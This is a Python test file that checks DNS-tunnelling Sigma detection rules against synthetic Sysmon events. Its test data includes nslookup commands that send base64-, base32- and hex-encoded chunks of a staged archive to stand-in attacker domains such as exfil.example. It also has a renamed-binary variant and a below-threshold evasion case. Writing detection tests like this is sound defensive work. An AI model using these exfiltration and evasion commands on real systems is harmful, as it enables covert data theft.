"""Test the DNS-tunnelling Sigma rules against labelled events.

Converts each rule with the pySigma SQLite backend, loads synthetic Sysmon Event ID 1
events into an in-memory SQLite table, runs the queries and compares the result with
the expected verdict for every event and every host.
"""
import base64
import io
import re
import sqlite3
import subprocess
import sys
import zipfile
from datetime import datetime, timedelta

RULES = "rules"
BASE = "rules/proc_creation_win_nslookup_dns_tunnelling_encoded_label.yml"
NSLOOKUP = r"C:\Windows\System32\nslookup.exe"
PS = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
CMD = r"C:\Windows\System32\cmd.exe"


def convert(path):
    out = subprocess.run(["sigma", "convert", "-t", "sqlite", path],
                         capture_output=True, text=True, check=True).stdout
    return "\n".join(l for l in out.splitlines() if not l.startswith("Parsing"))


def staged_archive_chunks(n=10):
    """Rebuild the scenario's shape: a ZIP of two stolen files, base64 encoded, split into n DNS labels."""
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_STORED) as z:
        z.writestr("ClientPortfolioSummary.xlsx", b"placeholder")
        z.writestr("InvestorPresentation2023.pptx", b"placeholder")
    b64 = base64.b64encode(buf.getvalue()).decode()
    size = -(-len(b64) // n)
    return [b64[i:i + size] for i in range(0, len(b64), size)]


t0 = datetime(2026, 12, 10, 17, 24, 38)
events = []  # (case, expected_base, host, ts, image, ofn, parent, cmdline)


def add(case, expect, host, offset_s, cmdline, image=NSLOOKUP, ofn="nslookup.exe", parent=PS):
    events.append((case, expect, host, (t0 + timedelta(seconds=offset_s)).isoformat(sep=" "),
                   image, ofn, parent, cmdline))


# --- True positives: the scenario's exfiltration burst (10 queries in 16 s, same parent) ---
chunks = staged_archive_chunks()
for i, c in enumerate(chunks):
    add(f"TP exfil chunk {i + 1}/{len(chunks)} ({len(c)} chars)", len(c) >= 25, "win-3450", i * 1.6,
        f'"{NSLOOKUP}" {c}.haz4rdw4re.io')

# --- Variants an attacker could use ---
add("TP base32 label + -type=txt", True, "win-3453", 0,
    f'nslookup -type=txt {base64.b32encode(b"ClientPortfolioSummary").decode().rstrip("=")}.exfil.example')
add("TP hex label", True, "win-3453", 400,
    "nslookup " + b"InvestorPresentation".hex() + ".exfil.example")
add("TP renamed binary (OriginalFileName)", True, "win-3454", 0,
    r"C:\Users\Public\svc.exe UEsDBBQAAAAIAAAAIQBvAGUAcgB.exfil.example",
    image=r"C:\Users\Public\svc.exe")

# --- Benign lookups (should not match) ---
add("FP-check plain domain", False, "win-3451", 0, "nslookup google.com", parent=CMD)
add("FP-check MX record", False, "win-3451", 10, "nslookup -type=mx tryhatme.com", parent=CMD)
add("FP-check long AWS ELB hostname", False, "win-3451", 20,
    "nslookup internal-webapp-prod-1234567890.us-east-1.elb.amazonaws.com", parent=CMD)
add("FP-check DKIM selector", False, "win-3451", 30, "nslookup -type=txt selector1._domainkey.example.com", parent=CMD)
add("FP-check reverse lookup", False, "win-3451", 40, "nslookup 8.8.8.8", parent=CMD)
add("FP-check interactive mode", False, "win-3451", 50, "nslookup", parent=CMD)
add("FP-check ping with encoded name (not nslookup)", False, "win-3451", 60,
    "ping UEsDBBQAAAAIAAAAIQBvAGUAcgB.exfil.example", image=r"C:\Windows\System32\PING.EXE", ofn="ping.exe")
# A legitimate long hex label: the base rule fires once (known FP), the burst rule should not.
add("Known FP: single CDN hash hostname", True, "win-3455", 0,
    "nslookup a1b2c3d4e5f6a7b8c9d0e1f2a3b4.cdn.example.net", parent=CMD)

# --- Evasion: chunks kept under the 25-character threshold ---
for i in range(10):
    add(f"Evasion 20-char chunk {i + 1}", False, "win-3452", i * 2,
        f"nslookup {'QUJDREVGR0hJSktMTU5PUFFSU1RV'[:20]}.exfil.example")

db = sqlite3.connect(":memory:")
db.create_function("REGEXP", 2, lambda p, s: s is not None and re.search(p, s) is not None)
db.execute("CREATE TABLE logs (timestamp TEXT, Computer TEXT, Image TEXT, OriginalFileName TEXT, "
           "ParentImage TEXT, CommandLine TEXT, case_name TEXT, expected INTEGER)")
db.executemany("INSERT INTO logs VALUES (?,?,?,?,?,?,?,?)",
               [(ts, host, img, ofn, par, cmd, case, int(exp))
                for case, exp, host, ts, img, ofn, par, cmd in events])

# --- Base rule: per-event verdicts ---
base_sql = convert(BASE)
hits = {r[0] for r in db.execute(base_sql.replace("SELECT *", "SELECT rowid", 1))}
fails = 0
print("BASE RULE (single event)")
for rowid, case, expected, host in db.execute("SELECT rowid, case_name, expected, Computer FROM logs"):
    got = rowid in hits
    ok = got == bool(expected)
    fails += not ok
    print(f"  {'PASS' if ok else 'FAIL'}  {'match ' if got else 'no    '} {host:9} {case}")

# --- Burst rule: per-host alerts ---
# The burst rule references the base rule by id, so convert both together.
both = subprocess.run(["sigma", "convert", "-t", "sqlite", RULES], capture_output=True, text=True, check=True).stdout
burst_sql = [q for q in both.split("\n") if q.startswith("WITH")][0]
alerts = db.execute(burst_sql).fetchall()
alert_hosts = {}
for a in alerts:
    host = re.search(r'"Computer":"([^"]+)"', a[1]).group(1)
    alert_hosts[host] = max(alert_hosts.get(host, 0), a[6])
expected_hosts = {"win-3450"}
print("\nBURST RULE (>= 3 in 5 min, by host)")
for host in sorted({e[2] for e in events}):
    got = host in alert_hosts
    ok = got == (host in expected_hosts)
    fails += not ok
    detail = f"alert, {alert_hosts[host]} events" if got else "no alert"
    print(f"  {'PASS' if ok else 'FAIL'}  {host:9} {detail}")

print(f"\nChunk lengths: {[len(c) for c in chunks]}  first chunk starts: {chunks[0][:5]}")
print(f"{'ALL TESTS PASSED' if fails == 0 else f'{fails} FAILED'}")
sys.exit(1 if fails else 0)
